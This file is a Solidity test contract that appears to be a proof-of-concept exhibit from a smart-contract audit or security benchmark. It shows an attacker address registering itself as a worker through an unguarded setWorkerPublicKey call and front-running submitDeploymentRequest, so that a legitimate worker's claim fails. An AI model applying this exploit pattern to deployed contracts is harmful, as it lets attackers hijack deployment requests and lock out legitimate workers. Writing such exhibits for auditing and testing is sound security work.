// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L13_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77AC);
    bytes32 internal constant PROJ1 = bytes32(uint256(1));
    bytes32 internal constant PROJ2 = bytes32(uint256(2));

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _setupPayment();

        bytes32 req1 = _createAgent(PROJ1);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("legitClaim", address(blueprint), _claimData(PROJ1, req1));
        assertTrue(okBefore, "legit claim before attack failed");

        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i; i < workers.length; i++) {
            if (workers[i] == ATTACKER) found = true;
        }
        assertTrue(found, "attacker not in worker registry");

        bytes32 req2 = _createAgent(PROJ2);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(PROJ2, req2);

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("legitClaim", address(blueprint), _claimData(PROJ2, req2));
        assertFalse(okAfter, "legit claim after attack should fail");
    }
}
